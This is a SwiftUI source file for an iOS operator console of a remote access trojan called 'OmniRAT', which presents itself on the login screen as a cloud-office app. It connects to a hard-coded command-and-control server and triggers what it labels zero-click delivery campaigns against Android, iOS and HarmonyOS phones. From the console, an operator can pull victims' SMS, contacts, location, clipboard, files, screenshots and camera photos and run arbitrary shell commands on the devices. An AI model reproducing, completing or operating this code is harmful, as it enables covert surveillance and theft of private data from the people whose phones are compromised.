import SwiftUI
import UIKit

private struct QuickAction: Identifiable {
    let op: String
    let title: String
    let args: [String: Any]
    var id: String { op }
}

private let quickActions: [QuickAction] = [
    QuickAction(op: "device.info", title: "设备信息", args: [:]),
    QuickAction(op: "screenshot", title: "截屏", args: [:]),
    QuickAction(op: "location.get", title: "定位", args: [:]),
    QuickAction(op: "sms.list", title: "短信", args: [:]),
    QuickAction(op: "contacts.list", title: "联系人", args: [:]),
    QuickAction(op: "notifications.list", title: "通知", args: [:]),
    QuickAction(op: "apps.list", title: "应用", args: [:]),
    QuickAction(op: "files.list", title: "文件", args: [:]),
    QuickAction(op: "clipboard.get", title: "剪贴板", args: [:]),
    QuickAction(op: "camera.snap", title: "拍照", args: ["camera": "rear"]),
]

@MainActor
final class AppModel: ObservableObject {
    @Published var baseURL: String {
        didSet { UserDefaults.standard.set(baseURL, forKey: "omnirat.url") }
    }
    @Published var username: String {
        didSet { UserDefaults.standard.set(username, forKey: "omnirat.user") }
    }
    @Published var password = ""
    @Published var session: String {
        didSet { UserDefaults.standard.set(session, forKey: "omnirat.session") }
    }
    @Published var loggedIn = false
    @Published var loginError: String?
    @Published var apiKey: String {
        didSet { UserDefaults.standard.set(apiKey, forKey: "omnirat.key") }
    }
    @Published var devices: [Device] = []
    @Published var campaigns: [Campaign] = []
    @Published var targets: [Target] = []
    @Published var selectedId: String?
    @Published var busy = false
    @Published var errorText: String?
    @Published var resultTitle = ""
    @Published var resultText = ""
    @Published var resultImage: UIImage?
    @Published var resultOK = true

    init() {
        let d = UserDefaults.standard
        baseURL = d.string(forKey: "omnirat.url") ?? "https://c2.26576.uk"
        username = d.string(forKey: "omnirat.user") ?? "admin"
        session = d.string(forKey: "omnirat.session") ?? ""
        apiKey = d.string(forKey: "omnirat.key") ?? ""
        loggedIn = !session.isEmpty
    }

    private var client: ApiClient { ApiClient(baseURL: baseURL, apiKey: apiKey, session: session) }

    func login() async {
        loginError = nil
        busy = true
        defer { busy = false }
        do {
            let res = try await ApiClient.login(baseURL: baseURL,
                                          username: username.trimmingCharacters(in: .whitespaces),
                                          password: password)
            session = res.token
            username = res.user
            password = ""
            loggedIn = true
            await refresh()
        } catch {
            loginError = error.localizedDescription
        }
    }

    func logout() async {
        _ = try? await client.logout()
        session = ""
        loggedIn = false
        devices = []
        campaigns = []
        targets = []
        selectedId = nil
        errorText = nil
        resultText = ""
        resultImage = nil
    }

    func refresh() async {
        do {
            async let d = client.devices()
            async let c = client.campaigns()
            async let t = client.targets()
            let (devs, camps, tgs) = try await (d, c, t)
            devices = devs
            campaigns = camps
            targets = tgs
            errorText = nil
        } catch {
            if (error as NSError).code == 401 {
                session = ""
                loggedIn = false
                errorText = "登录已失效，请重新登录"
            } else {
                errorText = "连接失败: " + error.localizedDescription
            }
        }
    }

    func fire(_ platform: String) async {
        do {
            _ = try await client.fire(platform: platform)
            await refresh()
        } catch {
            errorText = "投递失败: " + error.localizedDescription
        }
    }

    func run(_ op: String, title: String, args: [String: Any] = [:]) async {
        guard let id = selectedId, !busy else { return }
        busy = true
        resultOK = true
        resultImage = nil
        resultTitle = title + " · " + op
        resultText = "已下发，等待被控端回传…"
        defer { busy = false }
        do {
            let cmd = try await client.exec(deviceId: id, op: op, args: args)
            resultOK = (cmd.status == "done") && (cmd.ok == true)
            if let b64 = cmd.dataB64, let mime = cmd.mime, mime.hasPrefix("image/"),
               let data = Data(base64Encoded: b64), let img = UIImage(data: data) {
                resultImage = img
                resultText = cmd.output ?? mime
            } else {
                let raw = (cmd.ok == true) ? (cmd.output ?? "(无输出)") : (cmd.error ?? cmd.output ?? "执行失败")
                resultText = Self.pretty(raw)
            }
        } catch {
            resultOK = false
            resultText = error.localizedDescription
        }
    }

    static func pretty(_ text: String) -> String {
        guard let data = text.data(using: .utf8),
              let obj = try? JSONSerialization.jsonObject(with: data),
              let pretty = try? JSONSerialization.data(withJSONObject: obj,
                                                       options: [.prettyPrinted, .sortedKeys, .withoutEscapingSlashes]),
              let str = String(data: pretty, encoding: .utf8) else { return text }
        return str
    }
}

struct ContentView: View {
    @StateObject private var model = AppModel()
    @State private var showSettings = false

    var body: some View {
        Group {
            if model.loggedIn {
                mainList
            } else {
                LoginView(model: model)
            }
        }
        .preferredColorScheme(.dark)
    }

    private var mainList: some View {
        NavigationStack {
            List {
                Section("零点击投递") {
                    HStack(spacing: 6) {
                        ForEach(PlatformMeta.order, id: \.self) { p in
                            Button {
                                Task { await model.fire(p) }
                            } label: {
                                Text("投递 " + PlatformMeta.label(p)).font(.caption).lineLimit(1)
                            }
                            .buttonStyle(.bordered)
                            .tint(Self.color(p))
                        }
                    }
                    ForEach(PlatformMeta.order, id: \.self) { p in
                        if let camp = model.campaigns.first(where: { $0.platform == p }) {
                            HStack {
                                Text(PlatformMeta.label(p)).font(.caption).foregroundColor(Self.color(p))
                                Spacer()
                                Text(Self.stageText(camp)).font(.caption).foregroundColor(.secondary)
                            }
                        }
                    }
                }
                ForEach(PlatformMeta.order, id: \.self) { p in
                    let list = model.devices.filter { $0.platform == p }
                    Section("\(PlatformMeta.label(p)) · \(list.count)") {
                        if list.isEmpty {
                            Text("暂无设备").font(.caption).foregroundColor(.secondary)
                        }
                        ForEach(list) { d in
                            NavigationLink {
                                DeviceDetailView(model: model, deviceId: d.id)
                            } label: {
                                DeviceRow(d: d)
                            }
                        }
                    }
                }
                if let err = model.errorText {
                    Section { Text(err).font(.caption).foregroundColor(.red) }
                }
            }
            .navigationTitle("OmniRAT 控制台")
            .toolbar {
                ToolbarItem(placement: .navigationBarLeading) {
                    Button("设置") { showSettings = true }
                }
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("刷新") { Task { await model.refresh() } }
                }
            }
            .sheet(isPresented: $showSettings) { SettingsView(model: model) }
            .refreshable { await model.refresh() }
            .task {
                await model.refresh()
                while !Task.isCancelled {
                    try? await Task.sleep(nanoseconds: 8_000_000_000)
                    await model.refresh()
                }
            }
        }
    }

    static func color(_ platform: String) -> Color {
        switch platform {
        case "android": return Color(red: 0.20, green: 0.83, blue: 0.60)
        case "ios": return Color(red: 0.38, green: 0.65, blue: 0.98)
        case "harmony": return Color(red: 0.98, green: 0.44, blue: 0.52)
        default: return .gray
        }
    }

    static func stageText(_ camp: Campaign) -> String {
        switch camp.status {
        case "done": return "已上线 ✔"
        case "failed": return "投递失败 ✘"
        default: return "进行中: " + camp.stage
        }
    }
}

struct DeviceRow: View {
    let d: Device

    var body: some View {
        HStack(spacing: 10) {
            Circle()
                .fill(d.online ? ContentView.color(d.platform) : Color.gray.opacity(0.5))
                .frame(width: 9, height: 9)
            VStack(alignment: .leading, spacing: 2) {
                Text(d.name).font(.body.weight(.semibold))
                Text(d.osVersion + (d.online ? "" : " · 离线"))
                    .font(.caption).foregroundColor(.secondary).lineLimit(1)
            }
            Spacer()
            Text("#\(d.sessions)").font(.caption2).foregroundColor(.secondary)
        }
    }
}

struct SettingsView: View {
    @ObservedObject var model: AppModel
    @Environment(\.dismiss) private var dismiss

    var body: some View {
        NavigationStack {
            Form {
                Section("C2 连接") {
                    TextField("C2 地址", text: $model.baseURL)
                        .keyboardType(.URL)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    TextField("API Key (可选)", text: $model.apiKey)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                }
                Section("账号") {
                    LabeledContent("当前用户", value: model.username)
                    Button("退出登录") {
                        Task { await model.logout() }
                        dismiss()
                    }
                    .foregroundColor(.red)
                }
                Section {
                    Text("默认 C2 为 https://c2.26576.uk，账号 admin；换服务器时改 C2 地址后重新登录。")
                        .font(.caption)
                        .foregroundColor(.secondary)
                }
            }
            .navigationTitle("设置")
            .toolbar {
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("完成") { dismiss() }
                }
            }
        }
    }
}

struct DeviceDetailView: View {
    @ObservedObject var model: AppModel
    let deviceId: String
    @State private var shellCmd = "whoami"

    private var device: Device? { model.devices.first(where: { $0.id == deviceId }) }
    private let columns = [GridItem(.adaptive(minimum: 92), spacing: 8)]

    var body: some View {
        List {
            if let d = device {
                Section("设备") {
                    LabeledContent("平台", value: d.platformLabel)
                    LabeledContent("型号", value: d.model)
                    LabeledContent("系统", value: d.osVersion)
                    LabeledContent("状态", value: (d.online ? "在线" : "离线") + " · 会话 #\(d.sessions)")
                    LabeledContent("电量", value: d.batteryText)
                    LabeledContent("网络", value: d.networkText)
                    LabeledContent("前台应用", value: d.foreground)
                }
            }
            Section("快捷指令") {
                LazyVGrid(columns: columns, spacing: 8) {
                    ForEach(quickActions) { item in
                        Button(item.title) {
                            Task { await model.run(item.op, title: item.title, args: item.args) }
                        }
                        .buttonStyle(.bordered)
                        .disabled(model.busy)
                    }
                }
            }
            Section("Shell") {
                HStack {
                    TextField("cmd", text: $shellCmd)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    Button("执行") {
                        Task { await model.run("shell", title: "Shell", args: ["cmd": shellCmd]) }
                    }
                    .buttonStyle(.borderedProminent)
                    .disabled(model.busy)
                }
            }
            Section("执行结果") {
                if model.busy { ProgressView().frame(maxWidth: .infinity) }
                if let img = model.resultImage {
                    Image(uiImage: img)
                        .resizable()
                        .scaledToFit()
                        .frame(maxHeight: 520)
                        .clipShape(RoundedRectangle(cornerRadius: 12))
                }
                if !model.resultText.isEmpty {
                    Text(model.resultText)
                        .font(.system(size: 12, design: .monospaced))
                        .foregroundColor(model.resultOK ? .primary : .red)
                        .textSelection(.enabled)
                }
            }
        }
        .navigationTitle(device?.name ?? "设备")
        .navigationBarTitleDisplayMode(.inline)
        .task {
            model.selectedId = deviceId
            await model.refresh()
        }
        .refreshable { await model.refresh() }
    }
}


struct LoginView: View {
    @ObservedObject var model: AppModel

    var body: some View {
        NavigationStack {
            Form {
                Section("C2 服务器") {
                    TextField("C2 地址", text: $model.baseURL)
                        .keyboardType(.URL)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                }
                Section("账号登录") {
                    TextField("账号", text: $model.username)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    SecureField("密码", text: $model.password)
                }
                if let err = model.loginError {
                    Section {
                        Text(err).font(.caption).foregroundColor(.red)
                    }
                }
                Section {
                    Button {
                        Task { await model.login() }
                    } label: {
                        HStack {
                            Spacer()
                            if model.busy { ProgressView() } else { Text("登录").bold() }
                            Spacer()
                        }
                    }
                    .disabled(model.busy || model.username.isEmpty || model.password.isEmpty)
                }
                Section {
                    Text("有鱼云办公 · iOS 控制台。默认 C2 为 https://c2.26576.uk，与网页版 console.26576.uk 使用同一账号。")
                        .font(.caption)
                        .foregroundColor(.secondary)
                }
            }
            .navigationTitle("有鱼云办公 · 登录")
        }
    }
}
